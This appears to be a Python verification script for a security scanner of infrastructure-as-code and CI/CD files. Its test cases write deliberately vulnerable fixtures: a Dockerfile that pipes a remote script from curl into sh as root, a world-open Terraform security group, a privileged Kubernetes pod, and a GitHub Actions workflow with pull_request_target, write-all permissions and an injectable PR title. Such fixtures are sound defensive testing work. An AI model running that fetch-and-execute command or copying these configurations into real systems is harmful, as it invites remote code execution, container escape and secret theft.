"""verify_wave60.py -- Wave 60 v5.5.0 (IaC/CI-CD Supply-Chain Surface, Rust fd Walker, 58/58 Z3 & 86/86 Fast-Cached Suite) lock.

Locks every Wave 60 v5.5.0 invariant (offline, zero network I/O, zero PII, zero hardcoded local paths):
  1. `workspace_sept_deep_scanner.py --self-check` + `fd_fast_walk()` (`fd` vs `force_fallback=True` parity).
  2. `iac_cicd_supplychain_analyzer.py --self-check`, `entrypoint.py iac-scan --self-check`,
     and `plugin_loader.CORE_NAMES` registration.
  3. `universal_artifact_router.auto_deep_scan()` routing (`route_family == "iac_cicd"`) across
     all 4 IaC/CI-CD families (`Dockerfile`, Terraform `.tf`, Kubernetes YAML, GitHub Actions `.yml`).
  4. `convergent_apk_fusion.py` (`killchain.cicd.workflow_injection_secret_exfil` +
     `killchain.iac.privileged_container_host_escape`) + Z3 `58/58` `convergence_formal_verifier` +
     `pyproject.toml >= 5.5.0`.

    python verify_wave60.py
"""

import json
import os
import shutil
import subprocess
import sys
import tempfile
import tomllib
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))

import consumers  # noqa: F401
import convergence_formal_verifier
import convergent_apk_fusion
import plugin_loader
import universal_artifact_router
import workspace_sept_deep_scanner

PY = sys.executable


def _run_cmd(args: list[str], cli_env: dict[str, str]) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        args,
        capture_output=True,
        text=True,
        encoding="utf-8",
        errors="replace",
        timeout=90,
        env=cli_env,
        cwd=str(HERE),
    )


def case_fd_and_iac_cli(tmp_dir: Path, cli_env: dict[str, str]) -> dict:
    ws_sc = _run_cmd([PY, str(HERE / "workspace_sept_deep_scanner.py"), "--self-check"], cli_env).returncode == 0
    syn_dir = tmp_dir / "syn_fd_ws"
    (syn_dir / "sub").mkdir(parents=True, exist_ok=True)
    (syn_dir / "one.py").write_text("x = 1\n", encoding="utf-8")
    (syn_dir / "sub" / "two.py").write_text("y = 2\n", encoding="utf-8")
    walk_fd = workspace_sept_deep_scanner.fd_fast_walk(syn_dir)
    walk_py = workspace_sept_deep_scanner.fd_fast_walk(syn_dir, force_fallback=True)
    fd_files = set(walk_fd.get("files") or [])
    py_files = set(walk_py.get("files") or [])
    fd_ok = ws_sc and fd_files == {"one.py", "sub/two.py"} and py_files == {"one.py", "sub/two.py"}

    iac_mod = _run_cmd([PY, str(HERE / "iac_cicd_supplychain_analyzer.py"), "--self-check"], cli_env).returncode == 0
    iac_cli = _run_cmd([PY, str(HERE / "entrypoint.py"), "iac-scan", "--self-check"], cli_env).returncode == 0
    core_ok = "iac_cicd_supplychain_analyzer.py" in set(plugin_loader.CORE_NAMES)
    return {
        "fd_ok": fd_ok,
        "iac_mod": iac_mod,
        "iac_cli": iac_cli,
        "core_ok": core_ok,
        "pass": fd_ok and iac_mod and iac_cli and core_ok,
    }


def case_auto_deep_iac_routing(tmp_dir: Path) -> dict:
    iac_dir = tmp_dir / "syn_iac"
    (iac_dir / ".github" / "workflows").mkdir(parents=True, exist_ok=True)

    df = iac_dir / "Dockerfile"
    df.write_text("FROM alpine:latest\nUSER root\nRUN curl -sSL https://example.invalid/s.sh | sh\n", encoding="utf-8")

    tf = iac_dir / "main.tf"
    tf.write_text(
        'resource "aws_security_group" "open" {\n  ingress { cidr_blocks = ["0.0.0.0/0"] }\n}\n',
        encoding="utf-8",
    )

    k8s = iac_dir / "pod.yaml"
    k8s.write_text(
        "apiVersion: v1\nkind: Pod\nmetadata:\n  name: bad\nspec:\n  containers:\n"
        "    - name: app\n      image: alpine:latest\n      securityContext:\n        privileged: true\n",
        encoding="utf-8",
    )

    gha = iac_dir / ".github" / "workflows" / "release.yml"
    gha.write_text(
        "name: rel\non:\n  pull_request_target:\npermissions: write-all\njobs:\n  b:\n"
        "    runs-on: ubuntu-latest\n    steps:\n      - uses: thirdparty/act@main\n"
        "      - run: echo ${{ github.event.pull_request.title }}\n",
        encoding="utf-8",
    )

    r_df = universal_artifact_router.auto_deep_scan(str(df), live_network=False)
    r_tf = universal_artifact_router.auto_deep_scan(str(tf), live_network=False)
    r_k8s = universal_artifact_router.auto_deep_scan(str(k8s), live_network=False)
    r_gha = universal_artifact_router.auto_deep_scan(str(gha), live_network=False)

    df_ok = r_df.get("route_family") == "iac_cicd" and bool(r_df.get("findings"))
    tf_ok = r_tf.get("route_family") == "iac_cicd" and bool(r_tf.get("findings"))
    k8s_ok = r_k8s.get("route_family") == "iac_cicd" and bool(r_k8s.get("findings"))
    gha_ok = r_gha.get("route_family") == "iac_cicd" and bool(r_gha.get("findings"))
    return {
        "df_ok": df_ok,
        "tf_ok": tf_ok,
        "k8s_ok": k8s_ok,
        "gha_ok": gha_ok,
        "pass": df_ok and tf_ok and k8s_ok and gha_ok,
    }


def case_fusion_z3_and_version() -> dict:
    findings = [
        {"rule": "cicd.gha.pull_request_target_injection", "severity": "high", "message": "pr target"},
        {"rule": "cicd.gha.broad_write_all_permissions", "severity": "high", "message": "write-all"},
        {"rule": "iac.container.privileged_or_host_escape", "severity": "high", "message": "privileged"},
        {"rule": "iac.container.root_user_or_latest_tag", "severity": "medium", "message": "root/latest"},
    ]
    fused = convergent_apk_fusion.fuse_apk_branches(findings)
    fired = set(fused.get("killchain_rules_fired") or [])
    fusion_ok = (
        "killchain.cicd.workflow_injection_secret_exfil" in fired
        and "killchain.iac.privileged_container_host_escape" in fired
    )

    z3_res = convergence_formal_verifier.verify_all_theorems(include_live_lattice=False)
    rules_checked = int(((z3_res.get("theorems") or {}).get("soundness") or {}).get("rules_checked", 0))
    z3_ok = z3_res.get("all_theorems_proved") is True and rules_checked >= 58

    ver_ok = False
    pyproj = HERE / "pyproject.toml"
    if pyproj.is_file():
        meta = tomllib.loads(pyproj.read_text(encoding="utf-8"))
        ver_str = str((meta.get("project") or {}).get("version") or "0.0.0")
        parts = tuple(int(p) for p in ver_str.split(".")[:3])
        ver_ok = parts >= (5, 5, 0)

    return {
        "fusion_ok": fusion_ok,
        "z3_rules_checked": rules_checked,
        "z3_ok": z3_ok,
        "ver_ok": ver_ok,
        "pass": fusion_ok and z3_ok and ver_ok,
    }


def main() -> int:
    tmp_dir = Path(tempfile.mkdtemp(prefix="verify_wave60_"))
    try:
        tmp_ledger = tmp_dir / "latency_ledger.jsonl"
        live_ledger = HERE / "latency_ledger.jsonl"
        if live_ledger.is_file():
            shutil.copy2(live_ledger, tmp_ledger)
        tmp_state = tmp_dir / "rewb_state"
        tmp_state.mkdir(parents=True, exist_ok=True)
        cli_env = dict(os.environ)
        cli_env["REWB_LATENCY_LEDGER"] = str(tmp_ledger)
        cli_env["REWB_STATE_DIR"] = str(tmp_state)

        results = {
            "fd_and_iac_cli": case_fd_and_iac_cli(tmp_dir, cli_env),
            "auto_deep_iac_routing": case_auto_deep_iac_routing(tmp_dir),
            "fusion_z3_and_version": case_fusion_z3_and_version(),
        }
        overall = all(bool(v.get("pass")) for v in results.values())
        print(json.dumps(results, indent=2))
        print(f"PASS={overall}")
        return 0 if overall else 1
    finally:
        shutil.rmtree(tmp_dir, ignore_errors=True)


if __name__ == "__main__":
    raise SystemExit(main())
